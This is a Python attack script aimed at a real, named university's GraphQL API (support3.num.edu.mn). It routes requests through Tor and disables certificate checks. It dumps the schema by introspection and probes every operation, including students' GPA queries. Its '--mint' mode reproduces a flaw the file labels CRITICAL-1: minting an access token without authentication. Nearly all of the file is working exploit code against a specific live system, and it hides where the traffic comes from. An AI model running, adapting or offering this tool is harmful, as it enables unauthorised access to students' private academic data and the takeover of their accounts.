#!/usr/bin/env python3
"""
SISi+ Mobile GraphQL Surface Tool — sisi_gql_mobile.py
=======================================================
Uses the APK-derived GraphQL operations (mobile app surface) against
support3.num.edu.mn/api/hc/graphql.

Modes:
  --schema        dump full live schema (introspection)
  --probe         test every query/mutation (own sih) + report auth/binding
  --mint <hash>   reproduce CRITICAL-1: access(privateHash) token mint (no auth)
"""
import argparse
import json
import sys
import urllib3
from pathlib import Path

import requests
import ghost

urllib3.disable_warnings()
BASE = Path(__file__).parent
URL = "https://support3.num.edu.mn/api/hc/graphql"


def load_auth():
    d = json.loads((BASE / "auth_data.json").read_text())
    return d.get("access_token"), d.get("sih"), d.get("pub_hash")


class GQL:
    def __init__(self, token=None):
        self.s = ghost.session()
        self.s.verify = False
        self.token = token

    def call(self, query, variables=None, token=None):
        h = {"Content-Type": "application/json"}
        tok = token or self.token
        if tok:
            h["Authorization"] = f"Bearer {tok}"
        r = self.s.post(URL, json={"query": query, "variables": variables or {}}, headers=h, timeout=25)
        return r

    def introspection(self):
        q = """
        { __schema { queryType { name } mutationType { name }
          types { name kind
            fields { name args { name type { name kind ofType { name kind } } }
              type { name kind ofType { name kind } } } } } }
        """
        r = self.call(q)
        return r.json().get("data", {}).get("__schema", {})


def main():
    ghost.activate("tor")
    print("👻 whoami:", ghost.whoami())
    ap = argparse.ArgumentParser()
    ap.add_argument("--schema", action="store_true", help="dump schema")
    ap.add_argument("--probe", action="store_true", help="probe all ops with own sih")
    ap.add_argument("--mint", metavar="HASH", help="mint token via access(privateHash)")
    args = ap.parse_args()

    token, sih, pub = load_auth()
    g = GQL(token)

    if args.mint:
        r = g.call('mutation { access(privateHash: "%s") }' % args.mint, token=None)
        print(f"[mint] {r.status_code} → {r.text[:400]}")
        return

    if args.schema or args.probe:
        schema = g.introspection()
        if not schema:
            print("[!] introspection failed")
            return
        if args.schema:
            (BASE / "gql_schema_mobile.json").write_text(json.dumps(schema, indent=1))
            print(f"[*] schema saved → gql_schema_mobile.json ({len(schema.get('types', []))} types)")
        if args.probe:
            print("\n=== live probe (own sih, auth token) ===")
            for t in schema.get("types", []):
                if t.get("kind") != "OBJECT":
                    continue
                for f in t.get("fields", []) or []:
                    nm = f["name"]
                    if nm.startswith("__"):
                        continue
                    args_s = ", ".join(a["name"] for a in f.get("args", []) or [])
                    print(f"  {t['name']}.{nm}({args_s})")
            # targeted probes
            probes = [
                ('currentYearSemConst', '{ currentYearSemConst { currentYear currentSem } }'),
                ('courseStatistic 2026', '{ courseStatistic(yr: 2026) { currentYear currentSem } }'),
                ('studentCreditLimits', f'{{ studentCreditLimits {{ id }} }}'),
                ('studentGPA own', f'{{ studentGPA(sih: "{sih}") {{ id }} }}'),
            ]
            for label, q in probes:
                r = g.call(q)
                print(f"\n[{label}] {r.status_code} → {r.text[:160].replace(chr(10),' ')}")


if __name__ == "__main__":
    main()
